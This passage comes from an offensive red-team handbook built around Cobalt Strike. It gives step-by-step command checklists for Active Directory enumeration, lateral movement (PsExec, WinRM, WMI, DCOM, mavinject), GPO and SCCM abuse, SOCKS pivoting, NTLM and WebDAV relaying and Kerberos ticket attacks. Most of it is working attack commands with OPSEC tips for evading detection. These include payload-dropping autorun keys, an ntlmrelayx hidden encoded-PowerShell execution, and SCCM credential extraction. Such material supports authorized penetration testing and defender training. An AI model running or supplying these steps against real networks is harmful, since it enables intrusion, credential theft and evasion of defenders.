- [ ] Upload generated JSON files (computers, domains, gpos, groups, ous, users) via BloodHound CE UI: Administration > File Ingest.
- [ ] Query for kerberoastable users in BloodHound

```sql
MATCH (n:User) WHERE n.hasspn=true RETURN n
```

- [ ] Fill gaps — objects shown only as SIDs need additional LDAP queries

```bash
beacon> ldapsearch (objectsid=S-1-5-21-XXXX-XXXX-XXXX-XXXX) --attributes *,ntsecuritydescriptor
```


### 11.4 Restricted Groups and GPO Local Group Mapping


LDAP alone cannot reveal **restricted group** memberships — local group assignments pushed through GPOs. Without this data, BloodHound misses `AdminTo` edges. The policy files live in SYSVOL under each GPO's machine configuration.


#### Methodology


- [ ] Locate the restricted groups policy file in SYSVOL

```bash
\\[domain]\SysVol\[domain]\Policies\{GPO-GUID}\Machine\Microsoft\Windows NT\SecEdit\GptTmpl.inf
```

- [ ] Download and read `GptTmpl.inf` — look for `[Group Membership]` entries mapping domain SIDs to local group SIDs

```bash
[Group Membership]
*S-1-5-21-...-1107__Memberof = *S-1-5-32-544
*S-1-5-21-...-1107__Members =
```

- [ ] Cross-reference the domain SID in BloodHound and the local SID against Microsoft's well-known SID list.
- [ ] Add the `AdminTo` edge manually via Cypher

```sql
MATCH (x:Computer{objectid:'S-1-5-21-...-1110'})
MATCH (y:Group{objectid:'S-1-5-21-...-1107'})
MERGE (y)-[:AdminTo]->(x)
```


| Well-Known Local SID | Group |
| --- | --- |
| `S-1-5-32-544` | Administrators |
| `S-1-5-32-555` | Remote Desktop Users |
| `S-1-5-32-580` | Remote Management Users |


### 11.5 WMI Filters on GPOs


**WMI filters** restrict GPO application based on WMI queries (e.g., OS version, computer name). A GPO can have one WMI filter; a WMI filter can apply to multiple GPOs. BloodHound does not currently collect, display, or evaluate WMI filters, so you must verify them manually.


#### Methodology


- [ ] Check which GPOs have WMI filters applied

```bash
beacon> ldapsearch (objectClass=groupPolicyContainer) --attributes displayname,gPCWQLFilter
```

- [ ] Retrieve the WMI filter details using its GUID

```bash
beacon> ldapsearch (objectClass=msWMI-Som) --attributes name,msWMI-Name,msWMI-Parm2 --dn "CN=SOM,CN=WMIPolicy,CN=System,DC=[domain-component],DC=[tld]"
```

- [ ] Parse the `msWMI-Parm2` value to understand the WQL query and determine which computers are included or excluded.


The `msWMI-Parm2` format: `1;3;10;{length};WQL;{namespace};{query};`. For example, a filter targeting Windows 10+ uses `SELECT * from Win32_OperatingSystem WHERE Version like "10.%"`. Any computer not matching the WQL query is excluded from the GPO, even if it resides in the linked OU.


#### OPSEC


- Failure to check WMI filters can lead to incorrect assumptions about which computers a GPO applies to — you may target a machine where the expected local admin edge does not exist.


### 11.6 PowerView


**PowerView** is the classic PowerShell tool for domain enumeration. Its strength is proper PowerShell object output, enabling command chaining and piping. **SharpView** is a C# port with the same functionality but without PowerShell's piping capability. Both are heavily signatured and best suited for less mature environments.


| Cmdlet | Purpose |
| --- | --- |
| `Get-Domain` | Domain name, forest, domain controllers |
| `Get-DomainController` | DC names, OS versions, forest membership |
| `Get-ForestDomain` | All domains in the current forest |
| `Get-DomainPolicyData` | Password policy, lockout thresholds |
| `Get-DomainUser` | User objects and properties |
| `Get-DomainComputer` | Computer objects and DNS hostnames |
| `Get-DomainOU` | Organizational units |
| `Get-DomainGroup` | Domain groups |
| `Get-DomainGroupMember` | Members of a specific group |
| `Get-DomainGPO` | Group Policy Objects |
| `Get-DomainGPOLocalGroup` | GPOs modifying local groups via Restricted Groups / GPP |
| `Get-DomainGPOUserLocalGroupMapping` | Where a group has local admin via GPO |
| `Get-DomainTrust` | Domain trust relationships |


#### Methodology


- [ ] Import PowerView

```powershell
powershell-import C:\Tools\PowerSploit\Recon\PowerView.ps1
```

- [ ] Enumerate domain info and password policy

```powershell
powershell Get-Domain
powershell Get-DomainPolicyData | select -expand SystemAccess
```

- [ ] Enumerate users and group memberships

```powershell
powershell Get-DomainUser -Identity [user] -Properties DisplayName, MemberOf | fl
```

- [ ] Find groups matching a pattern

```powershell
powershell Get-DomainGroup | where Name -like "*Admins*" | select SamAccountName
```

- [ ] Enumerate group members

```powershell
powershell Get-DomainGroupMember -Identity "Domain Admins" | select MemberDistinguishedName
```

- [ ] Map GPO-based local admin access

```powershell
powershell Get-DomainGPOUserLocalGroupMapping -LocalGroup Administrators | select ObjectName, GPODisplayName, ContainerName, ComputerName | fl
```

- [ ] Enumerate domain trusts

```powershell
powershell Get-DomainTrust
```


#### OPSEC


- PowerView requires `powershell-import` which loads the script into the Beacon process — triggers Script Block Logging and AMSI.
- SharpView runs as a .NET assembly via `execute-assembly` — avoids PowerShell logging but is signatured by most EDR.
- Prefer `ldapsearch` BOF for production engagements; reserve PowerView/SharpView for less-defended environments.


### 11.7 ADSearch


**ADSearch** is a .NET tool for custom LDAP queries with cleaner output than SharpView. It supports arbitrary filters, specific attribute retrieval via `--attributes`, and JSON output via `--json`.


#### Methodology


- [ ] Search for all domain users

```powershell
execute-assembly C:\Tools\ADSearch\ADSearch\bin\Release\ADSearch.exe --search "objectCategory=user"
```

- [ ] Find groups matching a pattern

```powershell
execute-assembly C:\Tools\ADSearch\ADSearch\bin\Release\ADSearch.exe --search "(&(objectCategory=group)(cn=*Admins))"
```

- [ ] Return specific attributes for a group

```powershell
execute-assembly C:\Tools\ADSearch\ADSearch\bin\Release\ADSearch.exe --search "(&(objectCategory=group)(cn=MS SQL Admins))" --attributes cn,member
```


## 12. Lateral Movement


**Lateral movement** (MITRE TA0008) is the process of gaining access to additional computers on the network using legitimate remote management protocols and administrative credentials. The general pattern is: upload a payload to the target, execute it remotely, and connect to the resulting session.


### 12.1 Execution Primitives


Cobalt Strike provides two base primitives for remote execution. The `jump` command automates the full lateral movement workflow (upload, execute, connect, cleanup). The `remote-exec` command only handles execution, leaving the remaining steps to the operator.


| Command | Syntax | Purpose |
| --- | --- | --- |
| `jump` | `jump [technique] [target] [listener]` | Full lateral movement in one step |
| `remote-exec` | `remote-exec [method] [target] [command]` | Execute a command only; operator handles the rest |


#### 12.1.1 Jump Techniques


| Technique | Arch | Description |
| --- | --- | --- |
| `psexec` | x86 | Service EXE artifact via SCM |
| `psexec64` | x64 | Service EXE artifact via SCM |
| `psexec_psh` | x86 | PowerShell one-liner via SCM |
| `winrm` | x86 | PowerShell script via WinRM |
| `winrm64` | x64 | PowerShell script via WinRM |


#### 12.1.2 Remote-Exec Methods


| Method | Description | Returns Output |
| --- | --- | --- |
| `psexec` | Service Control Manager | No |
| `winrm` | WinRM (PowerShell) | Yes |
| `wmi` | WMI process create | No |


### 12.2 Windows Remote Management (WinRM)


WinRM is Microsoft's WS-Management implementation, allowing remote management via PowerShell. Payloads execute entirely in memory without touching disk. Beacons run in the context of the current or impersonated user inside `wsmprovhost.exe`.


#### Methodology


- [ ] Move laterally with WinRM

```powershell
jump winrm64 TARGET smb
```

- [ ] Use WinRM for remote enumeration (only remote-exec method that returns output)

```powershell
remote-exec winrm TARGET net sessions
```


#### OPSEC


- Beacon runs inside `wsmprovhost.exe` — this is normal when WinRM is used legitimately, producing false positives in detection
- PowerShell script block logs (Event ID 4104) can reveal payload artifacts, which is the most reliable detection vector
- WinRM uses Network logon type — no credentials are cached in LSASS on the target


### 12.3 PsExec


Named after the Sysinternals tool, this technique uploads a service binary to the target via `ADMIN$`, creates a Windows service to run it, then deletes both the service and the binary. The service binary spawns a temporary process, injects Beacon shellcode, and exits. Beacons always run as **SYSTEM**.


| Variant | Behavior |
| --- | --- |
| `psexec` / `psexec64` | Uploads a service EXE artifact to `ADMIN$` |
| `psexec_psh` | Executes a PowerShell one-liner (32-bit) — no binary on disk |


#### Methodology


- [ ] Move laterally with PsExec

```powershell
jump psexec64 TARGET smb
```

- [ ] Alternative — PowerShell variant (always 32-bit)

```powershell
jump psexec_psh TARGET smb
```


#### OPSEC


- New service creation (Event ID 4697) is relatively rare day-to-day and easy to detect
- Cobalt Strike uses a random 7-character alphanumeric string for both the service name and binary filename
- The `binPath` uses a UNC path to `ADMIN$` — defenders can search for `\\*\ADMIN$\*.exe` in 4697 events
- PsExec is considered one of the loudest lateral movement techniques


### 12.4 Windows Management Instrumentation (WMI)


WMI is available only through `remote-exec` (not `jump`). It uses WMI's `process call create` to spawn a process on the target. The operator must manually upload a payload, execute it, and connect to the resulting session. The process runs in the calling user's elevated context.


#### Methodology


- [ ] Upload a payload to the target via UNC path

```powershell
cd \\TARGET\ADMIN$
upload C:\Payloads\smb_x64.exe
```

- [ ] Execute the payload via WMI

```powershell
remote-exec wmi TARGET C:\Windows\smb_x64.exe
```

- [ ] Connect to the P2P Beacon

```powershell
link TARGET TSVCPIPE-pipe-name
```


#### OPSEC


- Processes started via WMI are children of `WmiPrvSE.exe` — defenders hunt for unusual child processes under this parent
- Requires dropping a payload to disk (unlike WinRM)


### 12.5 CoInitializeSecurity Caveat


Beacon's internal WMI implementation uses a BOF that calls `CoInitializeSecurity`, which sets the COM security context for the entire process. Per Microsoft documentation, this function can only be called once per process. If it gets called in User A's context, future BOFs cannot inherit User B's context for WMI calls.


#### Methodology


- [ ] If WMI returns access denied after impersonating a different user, run from a fresh process using `spawn`, `spawnas`, or an external tool

```powershell
execute-assembly C:\Tools\SharpWMI\SharpWMI.exe action=exec computername=TARGET command="C:\Windows\smb_x64.exe"
```


### 12.6 DCOM


Distributed Component Object Model (DCOM) has no built-in Beacon support, so external tools such as `Invoke-DCOM` are required. Different DCOM methods (e.g., `MMC20.Application`, `ShellWindows`) each work differently, making detection more difficult than PsExec or WMI.


#### Methodology


- [ ] Upload a payload to the target

```powershell
cd \\TARGET\ADMIN$
upload C:\Payloads\smb_x64.exe
```

- [ ] Execute via DCOM

```powershell
powershell-import C:\Tools\Invoke-DCOM.ps1
powershell Invoke-DCOM -ComputerName TARGET -Method MMC20.Application -Command C:\Windows\smb_x64.exe
```

- [ ] Connect to the P2P Beacon

```powershell
link TARGET TSVCPIPE-pipe-name
```


#### OPSEC


- With `MMC20.Application`, the spawned process is a child of `mmc.exe`
- Other DCOM methods may appear as children of `svchost.exe -k DcomLaunch`
- DCOM is harder to detect than PsExec because each method behaves differently


### 12.7 Custom Techniques


Both `jump` and `remote-exec` can be extended via Aggressor Script to register custom lateral movement techniques. These extensions can use any post-ex capability: PowerShell scripts, .NET assemblies, BOFs, and reflective DLLs.


#### 12.7.1 SCShell


**SCShell** is a variation of PsExec that modifies an existing service's binary path to point at the payload, starts it, then restores the original path. This avoids new service creation events entirely.


- [ ] Load the SCShell Aggressor script

```bash
Cobalt Strike > Script Manager > Load C:\Tools\SCShell\CS-BOF\scshell.cna
```

- [ ] Use the registered technique

```powershell
jump scshell64 TARGET smb
```


### 12.8 LOLBAS


**Living Off The Land Binaries and Scripts** (LOLBAS) are Microsoft-signed binaries with functionality useful to adversaries, such as arbitrary code execution or DLL injection. Using native Windows tools for lateral movement avoids dropping custom binaries onto the target.


#### 12.8.1 MavInject


`mavinject.exe` is a signed Microsoft binary in `System32` originally for App-V DLL injection. It can inject any arbitrary DLL into a target process.


- [ ] Enumerate processes on the remote target

```powershell
remote-exec winrm TARGET Get-Process -IncludeUserName | select Id, ProcessName, UserName | sort -Property Id
```

- [ ] Upload a DLL payload to the target

```powershell
cd \\TARGET\ADMIN$\System32
upload C:\Payloads\smb_x64.dll
```

- [ ] Inject the DLL into a chosen process via WMI

```powershell
remote-exec wmi TARGET mavinject.exe 1992 /INJECTRUNNING C:\Windows\System32\smb_x64.dll
```

- [ ] Connect to the P2P Beacon

```powershell
link TARGET TSVCPIPE-pipe-name
```


#### OPSEC


- Most mature organizations block LOLBAS via AppLocker or WDAC
- Process creation events from Sysmon easily flag known LOLBAS abuse
- LOLBAS techniques are more applicable to adversary emulation than simulation


### 12.9 Security Logon Types


After moving laterally, attempts to access domain resources from the new session may fail. This is a consequence of how Windows logon types handle credential caching, not a bug. Understanding logon types is critical to avoiding dead-end sessions.


| Type | ID | Description | Credentials in LSASS |
| --- | --- | --- | --- |
| Interactive | 2 | Console logon | Yes |
| Network | 3 | Remote logon (WinRM, PsExec, SMB) | No |
| Batch | 4 | Scheduled task | Yes |
| Service | 5 | Service account | Yes |
| NetworkCleartext | 8 | Network logon with plaintext credentials | Yes |
| NewCredentials | 9 | Clone token with new outbound creds (`runas /netonly`) | Yes |
| RemoteInteractive | 10 | RDP session | Yes |


Both WinRM and PsExec use **Network logon (type 3)**, the only type that does not cache credentials in LSASS. After a Network logon, the session holds only the service ticket used for authentication (e.g., HTTP for WinRM) — there is no TGT, so further Kerberos authentication to domain resources fails.


#### Methodology


- [ ] After lateral movement, check cached tickets to verify available credentials

```powershell
klist
```

- [ ] If no TGT is present, use an impersonation technique to populate the session with credentials

```powershell
make_token DOMAIN\user password
```

- [ ] Alternatively, pass a Kerberos ticket

```powershell
ptt /path/to/ticket.kirbi
```

- [ ] Consider whether enumeration can be performed from an existing session that already has credential material instead


### 12.10 Group Policy Abuse


**Group Policy Objects** (GPOs) control computer and user configuration across OUs. By default only Domain Admins can create and link GPOs, but these rights are frequently delegated to other groups. Compromising a principal with GPO write access enables code execution on every machine in the linked OU.


#### 12.10.1 Enumerate GPO Permissions


- [ ] Find principals that can create new GPOs

```powershell
powershell Get-DomainObjectAcl -Identity "CN=Policies,CN=System,DC=DOMAIN,DC=COM" -ResolveGUIDs | ? { $_.ObjectAceType -eq "Group-Policy-Container" -and $_.ActiveDirectoryRights -contains "CreateChild" } | % { ConvertFrom-SID $_.SecurityIdentifier }
```

- [ ] Find OUs where GPOs can be linked (WriteProperty on GP-Link)

```powershell
powershell Get-DomainOU | Get-DomainObjectAcl -ResolveGUIDs | ? { $_.ObjectAceType -eq "GP-Link" -and $_.ActiveDirectoryRights -match "WriteProperty" } | select ObjectDN,SecurityIdentifier | fl
```

- [ ] Find modifiable existing GPOs (filter out SYSTEM, DA, EA)

```powershell
powershell Get-DomainGPO | Get-DomainObjectAcl -ResolveGUIDs | ? { $_.ActiveDirectoryRights -match "CreateChild|WriteProperty" -and $_.SecurityIdentifier -match "S-1-5-21-.*-[\d]{4,10}" }
```

- [ ] Resolve the GPO name and identify linked OUs

```powershell
powershell Get-DomainGPO -Identity "CN={GUID},CN=Policies,CN=System,DC=DOMAIN,DC=COM" | select displayName, gpcFileSysPath
powershell Get-DomainOU -GPLink "{GUID}" | select distinguishedName
powershell Get-DomainComputer -SearchBase "OU=TARGET_OU,DC=DOMAIN,DC=COM" | select dnsHostName
```


#### 12.10.2 Create and Link a New GPO


- [ ] Verify RSAT GroupPolicy module is available

```powershell
powershell Get-Module -List -Name GroupPolicy | select -expand ExportedCommands
```

- [ ] Create a new GPO

```powershell
powershell New-GPO -Name "Evil GPO"
```

- [ ] Add an HKLM autorun key via GPO

```powershell
powershell Set-GPPrefRegistryValue -Name "Evil GPO" -Context Computer -Action Create -Key "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" -ValueName "Updater" -Value "C:\Windows\System32\cmd.exe /c \\DC\share\payload.exe" -Type ExpandString
```

- [ ] Link the GPO to the target OU

```powershell
powershell Get-GPO -Name "Evil GPO" | New-GPLink -Target "OU=Workstations,DC=DOMAIN,DC=COM"
```


#### 12.10.3 Modify an Existing GPO


- [ ] Use SharpGPOAbuse to add a computer startup script

```powershell
execute-assembly C:\Tools\SharpGPOAbuse\SharpGPOAbuse.exe --AddComputerScript --ScriptName startup.bat --ScriptContents "start /b \\DC\share\payload.exe" --GPOName "Vulnerable GPO"
```


#### OPSEC


- HKLM autorun keys require a reboot to execute
- GPO modifications in SYSVOL can be monitored via file integrity checks
- Immediate scheduled tasks via SharpGPOAbuse execute faster but generate additional event logs


### 12.11 SCCM / Configuration Manager


**Microsoft Configuration Manager** (SCCM/MCM/MECM) manages application deployments, updates, and compliance across an enterprise. With sufficient privilege (Full Administrator or Application Administrator over a collection), it can deploy scripts and applications to managed devices — making it a powerful lateral movement vector.


#### 12.11.1 Enumerate SCCM


- [ ] Find the management point and site code (no special privileges required)

```powershell
execute-assembly C:\Tools\SharpSCCM\SharpSCCM.exe local site-info --no-banner
```

- [ ] Alternative via WMI

```powershell
powershell Get-WmiObject -Class SMS_Authority -Namespace root\CCM | select Name, CurrentManagementPoint | fl
```

- [ ] Check the System Management container DACL for SCCM site servers

```powershell
execute-assembly C:\Tools\SharpSCCM\SharpSCCM.exe get site-info -d DOMAIN.COM --no-banner
```

- [ ] Enumerate collections (requires Read-Only Analyst role or higher)

```powershell
execute-assembly C:\Tools\SharpSCCM\SharpSCCM.exe get collections --no-banner
```

- [ ] List collection members

```powershell
execute-assembly C:\Tools\SharpSCCM\SharpSCCM.exe get collection-members -n COLLECTION_NAME --no-banner
```

- [ ] Get detailed device info

```powershell
execute-assembly C:\Tools\SharpSCCM\SharpSCCM.exe get devices -n HOSTNAME -p Name -p FullDomainName -p IPAddresses -p LastLogonUserName -p OperatingSystemNameandVersion --no-banner
```

- [ ] User hunting — find where a user last logged in

```powershell
execute-assembly C:\Tools\SharpSCCM\SharpSCCM.exe get devices -u USERNAME -p IPAddresses -p Name --no-banner
```


SCCM uses RBAC with scoped collections. The enumeration results depend entirely on the privileges of the user running the query. Last-login data is only refreshed every 7 days by default.


| SCCM Role | Capability |
| --- | --- |
| Read-Only Analyst | Enumerate collections, devices, users |
| Application Administrator | Deploy applications to collections |
| Full Administrator | Complete control over scoped collections |


#### 12.11.2 Deploy via SCCM


- [ ] Execute a command on all devices in a collection (runs as logged-in user)

```powershell
execute-assembly C:\Tools\SharpSCCM\SharpSCCM.exe exec -n COLLECTION_NAME -p C:\Windows\notepad.exe --no-banner
```

- [ ] Execute as SYSTEM on all devices regardless of user login state

```powershell
execute-assembly C:\Tools\SharpSCCM\SharpSCCM.exe exec -n COLLECTION_NAME -p "C:\Windows\System32\cmd.exe /c start /b \\DC\share\payload.exe" -s --no-banner
```


#### 12.11.3 Network Access Account Credentials


NAA credentials allow non-domain-joined machines to access SCCM Software Distribution Points. They are encrypted with DPAPI and stored locally on managed clients. These credentials are frequently over-privileged.


- [ ] Extract NAA credentials via WMI (requires local admin)

```powershell
execute-assembly C:\Tools\SharpSCCM\SharpSCCM.exe local naa -m wmi --no-banner
```

- [ ] Alternative — extract from disk

```powershell
execute-assembly C:\Tools\SharpSCCM\SharpSCCM.exe local naa -m disk --no-banner
```

- [ ] Test recovered credentials

```powershell
make_token DOMAIN\sccm_svc Password123
ls \\DC\c$
```


#### OPSEC


- SharpSCCM hides deployments from the GUI, but they remain visible until completion
- SCCM deployments are logged in Configuration Manager — SOC teams monitoring SCCM will see unexpected application deployments
- NAA credentials should only have read access to SDPs, but are often domain admin level


## 13. Pivoting


**Pivoting** (MITRE T1090) proxies traffic through a compromised host to reach network segments that are otherwise inaccessible from the attacker's machine. The two primary techniques are SOCKS proxies (tunnel traffic inbound) and reverse port forwards (tunnel traffic outbound). Both rely on the Beacon's C2 channel as the transport, so sleep time directly affects throughput.


### 13.1 SOCKS Proxies


A **SOCKS proxy** turns the team server into a relay: traffic from the attacker's local tools is forwarded through Beacon into the target network. This allows execution of tools (Python, GUI apps, Linux utilities) that cannot run natively on a compromised Windows host, while also reducing the detection surface because no post-ex code runs on the endpoint.


| Version | Auth Support | Logging | Command |
| --- | --- | --- | --- |
| SOCKS4a | None | No | `socks

` |
| SOCKS5 | Username/password | Yes | `socks  socks5 disableNoAuth   enableLogging` |


#### Methodology


- [ ] Start a SOCKS proxy on the pivot Beacon

```bash
socks 1080
```

- [ ] Confirm the port is listening on the team server

```bash
sudo ss -lpnt
```

- [ ] Reduce Beacon sleep for interactive proxy use

```bash
sleep 0
```


#### OPSEC


- The SOCKS port binds on all interfaces of the team server; any host with network access can interact with it. Use SOCKS5 with authentication to mitigate.
- Setting `sleep 0` makes the Beacon check in continuously, which is loud on the wire. Balance speed against stealth by using the lowest sleep time your tools can tolerate.


### 13.2 Proxychains (Linux)


**proxychains** wraps any TCP application and routes its traffic through a SOCKS proxy. ICMP and SYN scans cannot be tunneled, so tools like nmap require `-Pn` (disable ping) and `-sT` (TCP connect scan).


#### Methodology


- [ ] Edit `/etc/proxychains.conf`: comment out `proxy_dns` (line 38) and set the proxy entry to point at the team server

```bash
socks4 10.0.0.5 1080
```

- [ ] Scan internal hosts through the proxy

```bash
proxychains nmap -n -Pn -sT -p 445,3389,5985 [team-server-ip]
```

- [ ] Execute a remote shell via Impacket with plaintext credentials

```bash
proxychains smbexec.py '[DOMAIN]/[user]:[password]@[target]'
```

- [ ] Use Kerberos tickets with Impacket; convert kirbi to ccache if needed: Set the `KRB5CCNAME` environment variable

```bash
ticketConverter.py [user].kirbi [user].ccache
```


```bash
export KRB5CCNAME=/path/to/[user].ccache
```

- [ ] Run Impacket with Kerberos authentication

```bash
proxychains smbexec.py -no-pass -k -dc-ip [dc] [DOMAIN]/[user]@[target]
```



   Request a TGT with an AES256 hash via `getTGT.py`:
    ```bash
proxychains getTGT.py -dc-ip [dc-ip] -aesKey <aes256-hash> [domain]/[user]
```



### 13.3 Proxifier (Windows)


**Proxifier** forces Windows TCP traffic through a SOCKS proxy. It supports proxification rules that restrict which applications and destination subnets are tunneled, preventing unrelated traffic from hitting the proxy.


#### Methodology


- [ ] Add a proxy server entry in Proxifier: Profile > Proxy Servers > Add. Set the team server IP, port, and protocol (SOCKS4/SOCKS5).
- [ ] Create a proxification rule targeting the internal subnet (e.g., `10.10.120.0/24`). Leave applications as *Any*.
- [ ] For Kerberos authentication, add `*.domain.com` to the proxification rule target hosts so hostname-based Kerberos traffic is proxied.
- [ ] Add static host entries so hostnames resolve correctly

```powershell
Add-Content -Path C:\Windows\System32\drivers\etc\hosts -Value '[team-server-ip] [dc]'
```

- [ ] Launch tools with domain context using `runas /netonly`

```powershell
runas /netonly /user:[DOMAIN]\[user] mmc.exe
```

- [ ] Use RSAT cmdlets with a credential object

```powershell
$Cred = Get-Credential [DOMAIN]\[user]
Get-ADUser -Filter * -Credential $Cred -Server [dc]
```


### 13.4 Pivoting with Kerberos Tickets


Kerberos authentication requires hostnames (not IP addresses). When pivoting with Kerberos, you must have the correct service tickets loaded into the logon session before accessing resources. This applies to both Windows (Rubeus) and Linux (Impacket) tooling.


#### Methodology


- [ ] On Windows, create a sacrificial logon session with Rubeus `createnetonly`

```powershell
Rubeus.exe createnetonly /domain:[DOMAIN] /username:[user] /password:[password] /program:C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe /ticket:[user].kirbi /show
```

- [ ] Request the required service ticket and inject it

```powershell
Rubeus.exe asktgs /service:ldap/[dc] /ticket:[user].kirbi /dc:[dc] /ptt
```

- [ ] Confirm tickets in cache

```powershell
Rubeus.exe klist
```

- [ ] Run the target tool (RSAT, HeidiSQL, AD Explorer) from the same process

```powershell
Import-Module ActiveDirectory
Get-ADUser -Filter 'ServicePrincipalName -like "*"' -Server [dc]
```

- [ ] On Linux, obtain a TGT via delegation trick and convert

```bash
echo -en '<base64-ticket>' | base64 -d > user.kirbi
ticketConverter.py user.kirbi user.ccache
export KRB5CCNAME=user.ccache
```

- [ ] Access services through the proxy with Kerberos

```bash
proxychains mssqlclient.py -dc-ip [dc-ip] -no-pass -k [domain]/[user]@[linked-sql-target]
```


### 13.5 Browser Pivoting


Firefox with the **FoxyProxy** extension can route browser traffic through the Beacon SOCKS proxy to access internal web applications. Add a FoxyProxy entry pointing to the team server IP and SOCKS port, then browse to internal addresses directly.


#### Methodology


- [ ] Install FoxyProxy in Firefox and add a new proxy entry pointing to the team server SOCKS port.
- [ ] Enable the proxy profile and navigate to internal web applications by IP or hostname.


### 13.6 Reverse Port Forwards


**Reverse port forwards** tunnel traffic outward: the Beacon listens on a local port and relays inbound connections back to the team server, which forwards them to a specified host and port. This is the inverse of a SOCKS proxy and is used to deliver payloads or relay authentication from hosts that lack direct Internet access.


| Parameter | Description |
| --- | --- |
| `bind port` | Port Beacon listens on locally |
| `forward host` | Host the team server forwards traffic to |
| `forward port` | Port on the forward host |


#### Methodology


- [ ] Add a firewall rule to allow inbound traffic on the chosen port (requires local admin)

```bash
run netsh advfirewall firewall add rule name="Debug" dir=in action=allow protocol=TCP localport=28190
```

- [ ] Start the reverse port forward

```bash
rportfwd 28190 localhost 80
```

- [ ] From the restricted host, pull payloads through the pivot

```bash
remote-exec winrm [target] iwr http://[target]:28190/payload
```

- [ ] Clean up when finished

```bash
rportfwd stop 28190
run netsh advfirewall firewall delete rule name="Debug"
```


#### OPSEC


- If the Windows firewall is enabled and no allow rule exists, binding a port triggers a visible alert to the logged-in user. Always create the firewall rule before starting `rportfwd`.
- Standard users can bind to high ports (>1023). Binding to common ports (80, 443, 8080) requires local admin.
- Delete firewall rules and stop port forwards immediately after use to reduce the window of exposure.


### 13.7 NTLM Relaying


**NTLM relaying** intercepts NTLM authentication and replays it against another service. In a C2 context this requires multiple capabilities working together, a port-redirection driver (PortBender), a reverse port forward, ntlmrelayx on the team server, and a SOCKS proxy for the relay response path.


| Component | Role |
| --- | --- |
| `PortBender` | WinDivert driver that redirects port 445 traffic to a high port (e.g., 8445) |
| `rportfwd` | Tunnels redirected SMB traffic from the high port back to the team server |
| `ntlmrelayx` | Listens on the team server, relays captured authentication to the target |
| `socks` | Allows ntlmrelayx to send relay responses back into the target network |


#### Methodology


- [ ] Obtain a SYSTEM Beacon on the capture host. Allow inbound ports for SMB capture and payload delivery

```powershell
New-NetFirewallRule -DisplayName "8445-In" -Direction Inbound -Protocol TCP -Action Allow -LocalPort 8445
New-NetFirewallRule -DisplayName "8080-In" -Direction Inbound -Protocol TCP -Action Allow -LocalPort 8080
```

- [ ] Start reverse port forwards for SMB capture and download cradle

```bash
rportfwd 8445 localhost 445
rportfwd 8080 localhost 80
```

- [ ] Start a SOCKS proxy for ntlmrelayx response traffic

```bash
socks 1080
```

- [ ] Launch ntlmrelayx on the team server with a post-auth command

```bash
sudo proxychains ntlmrelayx.py -t smb://[dc-ip] -smb2support --no-http-server --no-wcf-server -c 'powershell -nop -w hidden -enc <payload>'
```

- [ ] Upload the WinDivert driver and load PortBender

```bash
cd C:\Windows\system32\drivers
upload C:\Tools\PortBender\WinDivert64.sys
```

- [ ] Redirect port 445 to 8445

```bash
PortBender redirect 445 8445
```

- [ ] Coerce or wait for authentication to the capture host (see section 13.8), then link to the resulting Beacon

```bash
link [dc] [pipe-name]
```

- [ ] Clean up; stop the PortBender job and kill its spawned process.


#### OPSEC


- The WinDivert driver load generates a driver load event (Sysmon Event ID 6). Defenders hunt for unsigned or unusual drivers in `C:\Windows\system32\drivers`.
- Port 445 redirection is a high-fidelity indicator; restrict the duration of the attack to minimize exposure.


### 13.8 Forcing NTLM Authentication


Coercing NTLM authentication from a privileged principal is the trigger for relay attacks. Several techniques can force authentication without direct user interaction.


| Technique | Mechanism | Requirements |
| --- | --- | --- |
| 1x1 image in email | Embed `` in an email body or signature | Control over a mailbox |
| Windows shortcut (.lnk) | Set the icon property to a UNC path; triggers on folder view, no click needed | Write access to a readable share |
| SpoolSample / PetitPotam | Abuse MS-RPRN or MS-EFS RPC to force machine account authentication | Authenticated domain access |


#### Methodology


- [ ] Drop a malicious .lnk on a public share

```powershell
$wsh = New-Object -ComObject wscript.shell
$shortcut = $wsh.CreateShortcut("\\[dc]\software\test.lnk")
$shortcut.IconLocation = "\\[ip]\test.ico"
$shortcut.Save()
```

- [ ] Trigger machine account authentication via SpoolSample or SharpSystemTriggers

```bash
execute-assembly SharpSpoolTrigger.exe [target] [target]@8888/pwned
```


### 13.9 Relaying WebDAV


**WebDAV** relay attacks target the WebClient service (which exposes the `DAV RPC SERVICE` named pipe). Because WebDAV uses HTTP, the attacker controls the destination port; no PortBender driver is needed. The captured machine account authentication can be relayed to LDAP to abuse RBCD or shadow credentials.


#### Methodology


- [ ] Enumerate hosts running the WebClient service

```bash
inline-execute GetWebDAVStatus_x64.o [target],[target]
```

- [ ] Start ntlmrelayx targeting LDAP with RBCD or shadow credentials

```bash
sudo proxychains ntlmrelayx.py -t ldaps://[dc-ip] --delegate-access -smb2support --http-port 8888
```

- [ ] Open the firewall and set a reverse port forward for the HTTP port

```powershell
New-NetFirewallRule -DisplayName "8888-In" -Direction Inbound -Protocol TCP -Action Allow -LocalPort 8888
```


```bash
rportfwd 8888 localhost 8888
```

- [ ] Trigger authentication via SharpSpoolTrigger pointing at the WebDAV port

```bash
execute-assembly SharpSpoolTrigger.exe [target] [target]@8888/pwned
```

- [ ] If using RBCD; compute the AES256 hash of the created machine account and perform S4U

```powershell
Rubeus.exe hash /domain:[domain] /user:[MACHINE$] /password:'<password>'
```


```powershell
Rubeus.exe s4u /user:[MACHINE$] /impersonateuser:[user] /msdsspn:cifs/[target] /aes256:<hash> /nowrap
```

- [ ] If using shadow credentials; base64-encode the dumped PFX and request a TGT

```bash
cat dumped.pfx | base64 -w 0
```


```powershell
Rubeus.exe asktgt /user:WKSTN-1$ /enctype:aes256 /certificate:<base64-pfx> /password:<pfx-pass> /nowrap
```

- [ ] Clean up: delete the fake machine account (RBCD) or remove the shadow credential keys.


#### OPSEC


- The WebClient service is `DEMAND_START` by default; it may not be running on all targets. Enumerate first with the `DAV RPC SERVICE` pipe check.
- Both RBCD and shadow credential attacks leave artifacts (machine accounts, msDS-KeyCredentialLink entries). Remove them immediately after the operation.


## 14. Kerberos


### 14.1 Protocol Overview


**Kerberos** replaced NTLM as the default domain authentication protocol since Windows Server 2000. It operates on a ticket-based system where principals (users and computers) authenticate through a central trusted server, the **Key Distribution Center (KDC)**. The protocol assumes no transport encryption and relies on shared-secret cryptography.


| Component | Description |
| --- | --- |
| **KDC** | Trusted source for authentication, runs on domain controllers. Contains the AS, TGS, and principal database. |
| **TGT** | Ticket Granting Ticket — issued after identity verification, used in lieu of re-entering credentials (single sign-on). |
